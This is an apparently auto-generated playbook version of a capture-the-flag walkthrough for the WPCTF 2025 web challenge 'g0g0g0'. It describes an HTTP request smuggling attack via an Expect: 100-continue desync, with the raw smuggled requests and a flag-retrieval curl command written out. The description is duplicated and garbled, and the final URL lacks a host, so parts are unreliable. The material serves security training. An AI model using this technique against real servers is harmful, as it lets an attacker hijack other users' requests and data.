# g0g0g0 (by @Alemmi and @7h4s)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F1F105AF0C3F9CB0`
> Repository: WuerthPhoenix/wpctf2025
> Original path: challenges/web/medium/gogogo/walkthrough.md
> Source: https://github.com/WuerthPhoenix/wpctf2025/blob/8dfbc16c6dcc43976fcd225208d5e466def5781a/challenges/web/medium/gogogo/walkthrough.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Wpctf 2025
**Difficulty:** 

## Description

The challenge consists of a: a PHP server with a simple file storage solution A ratelimiter written in Go A bot that periodically uploads the flag

## Concept

The challenge consists of a: a PHP server with a simple file storage solution A ratelimiter written in Go A bot that periodically uploads the flag

## Objective

Reproduce the documented solution for g0g0g0 (by @Alemmi and @7h4s) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Trigger desync
- Smuggling connection
- Get the flag

## Tools

curl, file

## Phases

### analysis: Trigger desync

To trigger the desync, we need to send an Expect: 100-Continue request to an endpoint that returns a non-informational status. For example, we can send a POST to the default file /index.nginx-debian.html and NGINX will answer 405

Documented artifact:
POST /index.nginx-debian.html HTTP/1.1
Host: images.example.com
Connection: close
Content-Type: image/png
Content-Length: 195
Expect: 100-continue

**Expected:** returns a non-informational status.

### analysis: Smuggling connection

So now we can trick the connection by sending a POST whose body consists of two other requests: A GET to make the connection keep-alived And a POST with a bigger content length. This will be the prefix to the bot request, so this request needs to be a valid post request

Documented artifact:
POST /index.php HTTP/1.1
Host: localhost:9998
User-Agent: curl/8.11.1
Content-Length: 254
Connection: close
Accept: */*
Cookie: PHPSESSID=111111
Accept-Encoding: gzip
X-Forwarded-For: {target_ip}

GET /pwned HTTP/1.1
Host: localhost:9998
Connection: keep-alive
User-Agent: curl/8.11.1

POST /index.php?filename=flag HTTP/1.1
Host: localhost:9998
Connection: keep-alive
User-Agent: curl/8.11.4
Content-Length: 470
Accept: */*
Cookie: PHPSESSID=111111

### flag_recovery: Get the flag

Now we have to wait ~30s for the bot request, and then we can take the flag with a simple curl.

```bash
curl -H 'Cookie: PHPSESSID=111111' 'http:///?filename=flag'
```

## Source

- Repository: `WuerthPhoenix/wpctf2025`
- Path: `challenges/web/medium/gogogo/walkthrough.md`
- Commit: `8dfbc16c6dcc43976fcd225208d5e466def5781a`
- URL: https://github.com/WuerthPhoenix/wpctf2025/blob/8dfbc16c6dcc43976fcd225208d5e466def5781a/challenges/web/medium/gogogo/walkthrough.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
